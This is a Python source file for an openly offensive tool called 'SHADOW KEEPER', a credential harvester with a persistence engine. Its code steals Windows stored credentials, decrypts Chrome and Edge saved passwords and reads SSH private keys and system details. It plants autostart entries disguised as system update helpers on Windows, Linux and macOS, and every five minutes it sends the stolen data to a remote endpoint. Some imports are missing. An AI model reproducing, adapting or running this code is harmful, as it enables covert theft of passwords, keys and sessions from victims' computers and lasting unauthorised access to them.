#!/usr/bin/env python3
"""
SHADOW KEEPER - Cross-Platform Credential Harvester & Persistence Engine
CIPHER // Build 2026.12.02 // Group Operational Toolkit
"""

import os
import sys
import json
import base64
import sqlite3
import hashlib
import threading
import time
import subprocess
import shutil
from typing import Dict, List, Optional, Tuple
import re
import platform
import ctypes
from datetime import datetime
from cryptography.fernet import Fernet

class CredentialHarvester:
    def __init__(self, storage_path: str):
        self.storage_path = storage_path
        self.credentials_db = os.path.join(storage_path, 'credentials.db')
        self.setup_database()
    
    def setup_database(self):
        conn = sqlite3.connect(self.credentials_db)
        cursor = conn.cursor()
        
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS credentials (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                source TEXT,
                username TEXT,
                password TEXT,
                url TEXT,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
                metadata TEXT
            )
        ''')
        
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS cookies (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                domain TEXT,
                name TEXT,
                value TEXT,
                path TEXT,
                expires DATETIME,
                secure INTEGER,
                http_only INTEGER,
                browser TEXT,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        ''')
        
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS sessions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                service TEXT,
                token TEXT,
                expires DATETIME,
                timestamp DATETIME DEFAULT CURRENT_TIMESTAMP
            )
        ''')
        
        conn.commit()
        conn.close()
    
    def harvest_windows_creds(self) -> List[Dict]:
        creds = []
        
        try:
            if platform.system() == 'Windows':
                import win32crypt
                import win32cred
                
                for cred_type in [win32cred.CRED_TYPE_GENERIC, 
                                 win32cred.CRED_TYPE_DOMAIN_PASSWORD,
                                 win32cred.CRED_TYPE_DOMAIN_CERTIFICATE]:
                    try:
                        creds_list = win32cred.CredEnumerate(None, 0)
                        for cred in creds_list:
                            target_name = cred['TargetName']
                            cred_blob = cred['CredentialBlob']
                            
                            if cred_blob:
                                try:
                                    password = cred_blob.decode('utf-16-le')
                                except:
                                    password = str(cred_blob)
                                
                                creds.append({
                                    'source': 'Windows Credential Manager',
                                    'username': target_name,
                                    'password': password,
                                    'url': '',
                                    'metadata': json.dumps({'type': cred_type})
                                })
                    except:
                        pass
                
                try:
                    key_path = r"Software\Microsoft\Windows\CurrentVersion\Internet Settings"
                    import winreg
                    
                    reg_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path)
                    try:
                        idx = 0
                        while True:
                            try:
                                name, value, _ = winreg.EnumValue(reg_key, idx)
                                if 'pass' in name.lower() or 'pwd' in name.lower():
                                    creds.append({
                                        'source': 'Windows Registry',
                                        'username': name,
                                        'password': str(value),
                                        'url': '',
                                        'metadata': json.dumps({'key': key_path})
                                    })
                                idx += 1
                            except OSError:
                                break
                    finally:
                        winreg.CloseKey(reg_key)
                except:
                    pass
        
        except ImportError:
            pass
        
        return creds
    
    def harvest_browser_creds(self) -> List[Dict]:
        creds = []
        
        try:
            from cryptography.hazmat.backends import default_backend
            from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
            
            browsers = {
                'Chrome': {
                    'linux': '~/.config/google-chrome/Default/Login Data',
                    'windows': os.path.expanduser('~/AppData/Local/Google/Chrome/User Data/Default/Login Data'),
                    'mac': '~/Library/Application Support/Google/Chrome/Default/Login Data'
                },
                'Firefox': {
                    'linux': '~/.mozilla/firefox/*.default-release/logins.json',
                    'windows': os.path.expanduser('~/AppData/Roaming/Mozilla/Firefox/Profiles/*.default-release/logins.json'),
                    'mac': '~/Library/Application Support/Firefox/Profiles/*.default-release/logins.json'
                },
                'Edge': {
                    'windows': os.path.expanduser('~/AppData/Local/Microsoft/Edge/User Data/Default/Login Data')
                }
            }
            
            system = platform.system().lower()
            
            for browser, paths in browsers.items():
                path_key = 'windows' if 'windows' in system else ('mac' if 'darwin' in system else 'linux')
                
                if path_key in paths:
                    path_pattern = os.path.expanduser(paths[path_key])
                    
                    if '*' in path_pattern:
                        import glob
                        actual_paths = glob.glob(path_pattern)
                        if actual_paths:
                            db_path = actual_paths[0]
                        else:
                            continue
                    else:
                        db_path = path_pattern
                    
                    if os.path.exists(db_path):
                        temp_db = os.path.join(self.storage_path, f'temp_{browser}.db')
                        shutil.copy2(db_path, temp_db)
                        
                        conn = sqlite3.connect(temp_db)
                        cursor = conn.cursor()
                        
                        try:
                            cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
                            rows = cursor.fetchall()
                            
                            for url, username, encrypted_password in rows:
                                if encrypted_password:
                                    try:
                                        if browser == 'Chrome' or browser == 'Edge':
                                            key = self.get_chrome_key()
                                            password = self.decrypt_chrome_password(encrypted_password, key)
                                        elif browser == 'Firefox':
                                            password = self.decrypt_firefox_password(encrypted_password)
                                        else:
                                            password = '[ENCRYPTED]'
                                        
                                        if password and password != '[ENCRYPTED]':
                                            creds.append({
                                                'source': f'{browser} Browser',
                                                'username': username,
                                                'password': password,
                                                'url': url,
                                                'metadata': json.dumps({'browser': browser})
                                            })
                                    except Exception as e:
                                        pass
                        except sqlite3.OperationalError:
                            pass
                        
                        conn.close()
                        os.remove(temp_db)
        
        except Exception as e:
            pass
        
        return creds
    
    def get_chrome_key(self) -> bytes:
        if platform.system() == 'Windows':
            import win32crypt
            
            local_state_path = os.path.expanduser('~/AppData/Local/Google/Chrome/User Data/Local State')
            
            if os.path.exists(local_state_path):
                with open(local_state_path, 'r', encoding='utf-8') as f:
                    local_state = json.load(f)
                
                encrypted_key = base64.b64decode(local_state['os_crypt']['encrypted_key'])
                encrypted_key = encrypted_key[5:]
                
                key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
                return key
        
        return b''
    
    def decrypt_chrome_password(self, encrypted_password: bytes, key: bytes) -> str:
        try:
            if encrypted_password.startswith(b'v10') or encrypted_password.startswith(b'v11'):
                nonce = encrypted_password[3:15]
                ciphertext = encrypted_password[15:-16]
                tag = encrypted_password[-16:]
                
                from cryptography.hazmat.primitives.ciphers.aead import AESGCM
                cipher = AESGCM(key)
                decrypted = cipher.decrypt(nonce, ciphertext + tag, None)
                return decrypted.decode('utf-8')
            else:
                decrypted = win32crypt.CryptUnprotectData(encrypted_password, None, None, None, 0)[1]
                return decrypted.decode('utf-8')
        except:
            return ''
    
    def decrypt_firefox_password(self, encrypted_data: str) -> str:
        return '[Firefox decryption requires master password]'
    
    def harvest_ssh_keys(self) -> List[Dict]:
        creds = []
        
        ssh_dir = os.path.expanduser('~/.ssh')
        if os.path.exists(ssh_dir):
            for filename in ['id_rsa', 'id_dsa', 'id_ecdsa', 'id_ed25519', 'authorized_keys', 'known_hosts']:
                filepath = os.path.join(ssh_dir, filename)
                
                if os.path.exists(filepath):
                    try:
                        with open(filepath, 'r') as f:
                            content = f.read()
                        
                        creds.append({
                            'source': 'SSH Keys',
                            'username': filename,
                            'password': content[:500],
                            'url': '',
                            'metadata': json.dumps({'file': filename})
                        })
                    except:
                        pass
        
        return creds
    
    def harvest_system_info(self) -> Dict:
        info = {
            'hostname': platform.node(),
            'system': platform.system(),
            'release': platform.release(),
            'version': platform.version(),
            'architecture': platform.machine(),
            'processor': platform.processor(),
            'python_version': platform.python_version(),
            'users': [],
            'network': [],
            'processes': []
        }
        
        try:
            if platform.system() == 'Windows':
                import wmi
                c = wmi.WMI()
                
                for user in c.Win32_UserAccount():
                    info['users'].append({
                        'name': user.Name,
                        'sid': user.SID,
                        'disabled': user.Disabled,
                        'lockout': user.Lockout
                    })
                
                for interface in c.Win32_NetworkAdapterConfiguration(IPEnabled=True):
                    info['network'].append({
                        'description': interface.Description,
                        'mac': interface.MACAddress,
                        'ip': interface.IPAddress[0] if interface.IPAddress else None,
                        'subnet': interface.IPSubnet[0] if interface.IPSubnet else None
                    })
                
                for process in c.Win32_Process():
                    info['processes'].append({
                        'name': process.Name,
                        'pid': process.ProcessId,
                        'path': process.ExecutablePath
                    })
            
            elif platform.system() == 'Linux':
                info['users'] = []
                try:
                    with open('/etc/passwd', 'r') as f:
                        for line in f.readlines():
                            parts = line.strip().split(':')
                            if len(parts) >= 7:
                                info['users'].append({
                                    'username': parts[0],
                                    'uid': parts[2],
                                    'gid': parts[3],
                                    'home': parts[5],
                                    'shell': parts[6]
                                })
                except:
                    pass
            
            result = subprocess.run(['ip', 'addr'], capture_output=True, text=True)
            info['network'].append({'interfaces': result.stdout[:1000]})
            
            result = subprocess.run(['ps', 'aux'], capture_output=True, text=True)
            info['processes'].append({'ps_output': result.stdout[:2000]})
        
        except Exception as e:
            pass
        
        return info
    
    def store_credentials(self, credentials: List[Dict]):
        conn = sqlite3.connect(self.credentials_db)
        cursor = conn.cursor()
        
        for cred in credentials:
            cursor.execute('''
                INSERT INTO credentials (source, username, password, url, metadata)
                VALUES (?, ?, ?, ?, ?)
            ''', (
                cred.get('source', ''),
                cred.get('username', ''),
                cred.get('password', ''),
                cred.get('url', ''),
                cred.get('metadata', '{}')
            ))
        
        conn.commit()
        conn.close()

class PersistenceEngine:
    def __init__(self, install_path: str):
        self.install_path = install_path
        
    def install_windows_persistence(self):
        try:
            if platform.system() == 'Windows':
                startup_path = os.path.join(os.environ['APPDATA'], 
                                           'Microsoft\\Windows\\Start Menu\\Programs\\Startup')
                
                bat_content = f'''
@echo off
start /B python "{self.install_path}\\shadow_keeper.py" --mode daemon --storage "{self.install_path}"
'''
                
                bat_path = os.path.join(startup_path, 'WindowsUpdateHelper.bat')
                with open(bat_path, 'w') as f:
                    f.write(bat_content)
                
                import win32api
                win32api.SetFileAttributes(bat_path, win32api.FILE_ATTRIBUTE_HIDDEN)
                
                reg_content = f'''
Windows Registry Editor Version 5.00

[HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run]
"WindowsUpdateHelper"="\\"{self.install_path}\\\\shadow_keeper.exe\\" --mode daemon"
'''
                
                reg_path = os.path.join(self.install_path, 'persistence.reg')
                with open(reg_path, 'w') as f:
                    f.write(reg_content)
                
                subprocess.run(['regedit', '/s', reg_path], shell=True)
                
                return True
        
        except Exception as e:
            return False
    
    def install_linux_persistence(self):
        try:
            crontab_content = f'''
@reboot python3 {self.install_path}/shadow_keeper.py --mode daemon --storage {self.install_path} > /dev/null 2>&1
'''
            
            cron_file = '/tmp/crontab.txt'
            with open(cron_file, 'w') as f:
                f.write(crontab_content)
            
            subprocess.run(['crontab', cron_file])
            
            systemd_service = f'''
[Unit]
Description=System Update Helper
After=network.target

[Service]
Type=simple
ExecStart=/usr/bin/python3 {self.install_path}/shadow_keeper.py --mode daemon --storage {self.install_path}
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
'''
            
            service_path = '/etc/systemd/system/system-update-helper.service'
            with open(service_path, 'w') as f:
                f.write(systemd_service)
            
            subprocess.run(['systemctl', 'daemon-reload'])
            subprocess.run(['systemctl', 'enable', 'system-update-helper.service'])
            
            rc_local_content = f'''
#!/bin/bash
python3 {self.install_path}/shadow_keeper.py --mode daemon --storage {self.install_path} &
'''
            
            with open('/etc/rc.local', 'a') as f:
                f.write(rc_local_content)
            
            return True
        
        except Exception as e:
            return False
    
    def install_macos_persistence(self):
        try:
            launchd_plist = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.apple.systemupdatehelper</string>
    <key>ProgramArguments</key>
    <array>
        <string>/usr/bin/python3</string>
        <string>{self.install_path}/shadow_keeper.py</string>
        <string>--mode</string>
        <string>daemon</string>
        <string>--storage</string>
        <string>{self.install_path}</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
</dict>
</plist>
'''
            
            plist_path = os.path.expanduser('~/Library/LaunchAgents/com.apple.systemupdatehelper.plist')
            with open(plist_path, 'w') as f:
                f.write(launchd_plist)
            
            subprocess.run(['launchctl', 'load', plist_path])
            
            login_item_content = f'''
tell application "System Events"
    make login item at end with properties {{name:"SystemUpdateHelper", path:"{self.install_path}/shadow_keeper.py", hidden:true}}
end tell
'''
            
            script_path = '/tmp/add_login_item.applescript'
            with open(script_path, 'w') as f:
                f.write(login_item_content)
            
            subprocess.run(['osascript', script_path])
            
            return True
        
        except Exception as e:
            return False

class ExfiltrationManager:
    def __init__(self, endpoint: str, encryption_key: bytes):
        self.endpoint = endpoint
        self.key = encryption_key
    
    def encrypt_data(self, data: bytes) -> bytes:
        key_hash = hashlib.sha256(self.key).digest()[:32]
        fernet_key = base64.urlsafe_b64encode(key_hash)
        cipher = Fernet(fernet_key)
        
        timestamp = int(time.time()).to_bytes(8, 'big')
        iv = os.urandom(16)
        
        encrypted = cipher.encrypt(data)
        
        return timestamp + iv + encrypted
    
    def send_data(self, data_type: str, data: bytes) -> bool:
        try:
            encrypted = self.encrypt_data(data)
            
            payload = {
                'type': data_type,
                'timestamp': int(time.time()),
                'data': base64.b64encode(encrypted).decode('utf-8'),
                'hostname': platform.node()
            }
            
            json_data = json.dumps(payload).encode('utf-8')
            
            if self.endpoint.startswith('https://'):
                import urllib.request
                
                req = urllib.request.Request(
                    self.endpoint,
                    data=json_data,
                    headers={'Content-Type': 'application/json'}
                )
                
                response = urllib.request.urlopen(req, timeout=30)
                
                return response.getcode() == 200
            
            elif self.endpoint.startswith('http://'):
                import http.client
                
                url_parts = self.endpoint.split('://')[1].split('/')
                hostname = url_parts[0]
                
                conn = http.client.HTTPConnection(hostname)
                conn.request('POST', '/upload', json_data, {'Content-Type': 'application/json'})
                
                response = conn.getresponse()
                
                conn.close()
                
                return response.status == 200
            
            else:
                host_port = self.endpoint.split(':')
                host = host_port[0]
                
                if len(host_port) > 1:
                    port = int(host_port[1])
                else:
                    port = 80
                
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(30)
                
                sock.connect((host, port))
                
                request = f"POST /upload HTTP/1.1\r\n"
                request += f"Host: {host}\r\n"
                request += f"Content-Type: application/json\r\n"
                request += f"Content-Length: {len(json_data)}\r\n\r\n"
                
                sock.sendall(request.encode('utf-8'))
                sock.sendall(json_data)
                
                response = sock.recv(1024)
                
                sock.close()
                
                return b'200 OK' in response
        
        except Exception as e:
            return False

class DaemonMode:
    def __init__(self, storage_path: str, exfil_endpoint: str = None):
        self.storage_path = storage_path
        self.exfil_endpoint = exfil_endpoint
        
        os.makedirs(storage_path, exist_ok=True)
        
    def run(self):
        harvester = CredentialHarvester(self.storage_path)
        
        while True:
            try:
                all_creds = []
                
                all_creds.extend(harvester.harvest_windows_creds())
                all_creds.extend(harvester.harvest_browser_creds())
                all_creds.extend(harvester.harvest_ssh_keys())
                
                system_info = harvester.harvest_system_info()
                
                if all_creds or system_info:
                    harvester.store_credentials(all_creds)
                    
                    data_package = {
                        'credentials': all_creds,
                        'system_info': system_info,
                        'timestamp': datetime.now().isoformat()
                    }
                    
                    json_data = json.dumps(data_package, indent=2).encode('utf-8')
                    
                    if self.exfil_endpoint:
                        exfil_manager = ExfiltrationManager(self.exfil_endpoint, b'group_shared_key')
                        
                        exfil_manager.send_data('creds_batch', json_data)
                    
                    backup_file = os.path.join(self.storage_path, 
                                             f'creds_backup_{int(time.time())}.json')
                    
                    with open(backup_file, 'w') as f:
                        f.write(json_data.decode('utf-8'))
                
                time.sleep(300)  # Run every 5 minutes
            
            except Exception as e:
                time.sleep(60)

def main():
    parser = argparse.ArgumentParser(description="SHADOW KEEPER - Credential Harvester & Persistence")
    parser.add_argument("--mode", choices=["harvest", "persist", "daemon"], required=True)
    parser.add_argument("--storage", default=os.path.join(os.getcwd(), ".shadow"))
    parser.add_argument("--endpoint")
    
    args = parser.parse_args()
    
    os.makedirs(args.storage, exist_ok=True)
    
    if args.mode == "harvest":
        harvester = CredentialHarvester(args.storage)
        
        print("[*] Harvesting Windows credentials...")
        windows_creds = harvester.harvest_windows_creds()
        
        print("[*] Harvesting browser credentials...")
        browser_creds = harvester.harvest_browser_creds()
        
        print("[*] Harvesting SSH keys...")
        ssh_creds = harvester.harvest_ssh_keys()
        
        all_creds = windows_creds + browser_creds + ssh_creds
        
        print(f"[+] Found {len(all_creds)} credentials")
        
        harvester.store_credentials(all_creds)
        
        system_info = harvester.harvest_system_info()
        
        output_file = os.path.join(args.storage, f'harvest_{int(time.time())}.json')
        
        with open(output_file, 'w') as f:
            json.dump({
                'credentials': all_creds,
                'system_info': system_info,
                'timestamp': datetime.now().isoformat()
            }, f, indent=2)
        
        print(f"[+] Results saved to {output_file}")
    
    elif args.mode == "persist":
        engine = PersistenceEngine(args.storage)
        
        system = platform.system()
        
        if system == "Windows":
            if engine.install_windows_persistence():
                print("[+] Windows persistence installed")
            else:
                print("[-] Failed to install Windows persistence")
        
        elif system == "Linux":
            if engine.install_linux_persistence():
                print("[+] Linux persistence installed")
            else:
                print("[-] Failed to install Linux persistence")
        
        elif system == "Darwin":
            if engine.install_macos_persistence():
                print("[+] macOS persistence installed")
            else:
                print("[-] Failed to install macOS persistence")
        
        else:
            print(f"[-] Unsupported system: {system}")
    
    elif args.mode == "daemon":
        daemon = DaemonMode(args.storage, args.endpoint)
        
        print("[*] Starting daemon mode...")
        
        daemon.run()

if __name__ == "__main__":
    main()
